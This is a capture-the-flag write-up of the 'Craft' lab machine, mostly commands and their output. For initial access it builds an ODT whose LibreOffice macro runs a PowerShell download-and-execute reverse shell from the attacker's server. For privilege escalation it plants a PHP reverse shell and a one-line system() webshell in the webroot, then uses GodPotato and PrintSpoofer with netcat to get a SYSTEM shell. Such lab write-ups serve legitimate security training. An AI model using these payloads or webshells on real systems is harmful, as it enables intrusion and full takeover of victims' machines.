# Craft

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.148.169
```

Open ports discovered:

- **80** — HTTP
    - Additional webpages:
        - http://192.168.148.169/upload.php
        - http://192.168.148.169/js/
        - http://192.168.148.169/assets/
        - http://192.168.148.169/css/
        - http://192.168.148.169/uploads/

Explored `http://192.168.148.169` in a browser — the site contains a section which allows file upload.

- Tried to upload a PHP reverse shell, but it seems like a `.odt` extension is required.
- Tried to bypass the `.odt` requirement using the techniques listed in https://www.verylazytech.com/pentesting-web/file-upload-vulnerabilities, but did not have any success.

Searched online for ODT attack vectors and found the following possible avenues: https://oscp.adot8.com/cool/client-side-attacks/odt-files

- Catch NTLMv2 hashes with badodf: https://github.com/rmdavy/badodf
- Catch a reverse shell using an ODT macro: https://medium.com/@akshay__0/initial-access-via-malicious-odt-macro-ac7f5d15796d
- Exploit **CVE-2023-2255** on LibreOffice: https://github.com/elweth-sec/CVE-2023-2255

LibreOffice was installed locally to build the ODT macro. The `.deb` bundle was downloaded from https://www.libreoffice.org/download/:

```
tar zxvf LibreOffice_26.8.3_Linux_x86-64_deb.tar.gz
cd LibreOffice_26.8.3.1_Linux_x86-64_deb
cd DEBS
sudo dpkg -i *.deb
```

A reverse shell ODT macro was created in LibreOffice:

- File > Save As... > `rev_shell.odt`
- Tools > Macros > Organize Macros > Basic...
- `rev_shell.odt` > New > set `rev_shell` as the name

```
Sub Main
    shell("cmd /c powershell -NoProfile -Command IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.208:9001/windows/shells/Invoke-ConPtyShell.ps1'); Invoke-ConPtyShell 192.168.45.208 4444")
End Sub
```

- Close
- Tools > Customize... > Events > Open Document > Macro... > `rev_shell.odt` > Standard > `rev_shell` > Main > Ok > Ok

The ODT file was uploaded through the web form, a Python server was started to serve `Invoke-ConPtyShell.ps1`, and the reverse shell was caught with `penelope`:

```
python3 -m http.server 9001

# penelope
PS C:\Program Files\LibreOffice\program> whoami
craft\thecybergeek
```

Retrieved the `local.txt` flag:

```
PS C:\Program Files\LibreOffice\program> cd C:\Users\thecybergeek\Desktop
PS C:\Users\thecybergeek\Desktop> type .\local.txt
ef32f0d363d9d87a7fbc522c7906f9f6
```

### Alternative Initial Access — mmg-odt.py malicious ODT generation

Rather than hand-crafting the macro in the LibreOffice GUI, the `mmg-odt.py` script from [MMG-LO](https://github.com/0bfxgh0st/MMG-LO) generates an ODT file with an embedded macro that executes a reverse shell. The generator is invoked with the target OS, the attacker IP and the listener port; a listener is started before the generated ODT is uploaded through the web form, and a reverse shell arrives shortly after the server opens the document.

```
python3 ~/tools/macros/Libre_Office/MMG-LO/mmg-odt.py windows 192.168.45.208 80
```

Credit: [Deimos — Craft - Intermediate](https://deimos-3.gitbook.io/deimos-docs/proving-grounds-practice/windows/craft-intermediate)

## Privilege escalation

Checked the current user privileges:

```
C:\Users\viewer\Desktop>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeCreateGlobalPrivilege       Create global objects          Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

Uploaded `winPEASany.exe` to the target for privilege escalation enumeration:

```
C:\Users\viewer\Desktop>certutil -urlcache -split -f http://192.168.45.208:9001/windows/enum/winPEASany.exe

PS C:\Users\thecybergeek\Desktop> .\winPEASany.exe
```

Important findings from the winPEAS output:

```
----------¦ PowerShell Settings (T1059.001)
    PowerShell v2 Version: 2.0
    PowerShell v5 Version: 5.1.17763.1
    PowerShell Core Version:
    Transcription Settings:
    Module Logging Settings:
    Scriptblock Logging Settings:
    PS history file: C:\Users\thecybergeek\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
    PS history size: 1544B

+----------¦ Interesting Services -non Microsoft- (T1007)
    ApacheHTTPServer(Apache Software Foundation - Apache HTTP Server)["C:\Xampp\apache\bin\httpd.exe" [arguments redacted]] - Auto - Running
    Possible DLL Hijacking in binary folder: C:\Xampp\apache\bin (Users [Allow: AppendData/CreateDirectories WriteData/CreateFiles])
    Apache/2.4.48 (Win64)
```

The PowerShell history file at `C:\Users\thecybergeek\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` was read — nothing interesting.

`C:\xampp\mysql\bin\my.ini` was read — nothing interesting.

Listed the user accounts on the machine:

```
PS C:\Users\thecybergeek\Desktop> net user

User accounts for \\CRAFT

-------------------------------------------------------------------------------

Administrator            apache                   DefaultAccount
Guest                    thecybergeek             WDAGUtilityAccount
```
- The `apache` user could be running the web server and may have more privileges.

Uploaded a PHP reverse shell into the webroot:

```
PS C:\Users\thecybergeek\Desktop> cd C:\Xampp\htdocs
PS C:\Xampp\htdocs> certutil -urlcache -split -f http://192.168.45.208:9001/reverse_shell.php
```
- PentestMonkey's PHP reverse shell did not work; Ivan Sincek's was used instead.

Browsed to `http://192.168.148.169/reverse_shell.php` and caught the reverse shell with `penelope`:

```
C:\xampp\htdocs>whoami
craft\apache
```

Checked the user privileges:

```
C:\xampp\htdocs>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeTcbPrivilege                Act as part of the operating system       Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

Used GodPotato and caught the privileged shell with `penelope`:

```
C:\Users\apache>cd C:\Users\apache

C:\Users\apache>powershell "iwr http://192.168.45.208:9001/windows/shells/nc64.exe -o C:\Users\apache\nc.exe"

C:\Users\apache>dir C:\Windows\Microsoft.NET\Framework\
...
12/08/2026  03:30 AM    <DIR>          v4.0.30319

C:\Users\apache>powershell "iwr http://192.168.45.208:9001/windows/privesc/GodPotato-NET4.exe -o C:\Users\apache\GodPotato.exe"

C:\Users\apache>GodPotato.exe -cmd "C:\Users\apache\nc.exe 192.168.45.208 4444 -e cmd.exe"

# penelope
C:\Windows\system32>whoami
C:\Users\Administrator\Desktop>echo %USERNAME%
CRAFT$
```
- `whoami` and `echo %USERNAME%` appeared to return an empty username.

Retrieved the `proof.txt` flag:

```
C:\Windows\system32>cd C:\Users\Administrator\Desktop
C:\Users\Administrator\Desktop>type proof.txt
912084b11d0af57d125bfeb40f4f42ce
```

### Alternative Privilege Escalation — cmd.php one-line webshell

Instead of uploading a full PHP reverse shell, a one-line PHP webshell can be written directly into the Apache webroot. The webshell executes whatever is passed in the `cmd` URL parameter through `system()`, and commands are then run as the `apache` account over HTTP from the attacker machine:

```
echo ^<?php system($_GET['cmd']); ?^> > C:\xampp\htdocs\cmd.php
```

```
curl "http://192.168.148.169/cmd.php?cmd=whoami"
# craft\apache

curl "http://192.168.148.169/cmd.php?cmd=whoami+/priv"
# SeImpersonatePrivilege Impersonate a client after authentication Enabled
```

Credit: [The Husky Hacker — Craft Writeup - Proving Grounds](https://hackindex.io/writeups/craft)

### Alternative Privilege Escalation — PrintSpoofer64

Rather than GodPotato, the `apache` account's `SeImpersonatePrivilege` can be abused with `PrintSpoofer64.exe`. `PrintSpoofer64.exe` and `nc64.exe` are downloaded into the webroot, then PrintSpoofer is triggered with the netcat reverse shell as its command. In the credited write-up the trigger is issued through a `cmd.php` webshell in the webroot that executes commands via its `cmd` URL parameter, and the resulting shell lands as `nt authority\system`:

```
iwr http://192.168.45.208/PrintSpoofer64.exe -o C:\xampp\htdocs\PrintSpoofer64.exe

iwr http://192.168.45.208/nc64.exe -o C:\xampp\htdocs\nc64.exe

http://192.168.148.169/cmd.php?cmd=C:\xampp\htdocs\PrintSpoofer64.exe -c "C:\xampp\htdocs\nc64.exe 192.168.45.208 443 -e cmd"

rlwrap nc -lnvp 443
```

Credit: [randalltr — PG Practice Craft](https://github.com/randalltr/oscp-pg-practice-writeups/blob/main/craft/craft.md)
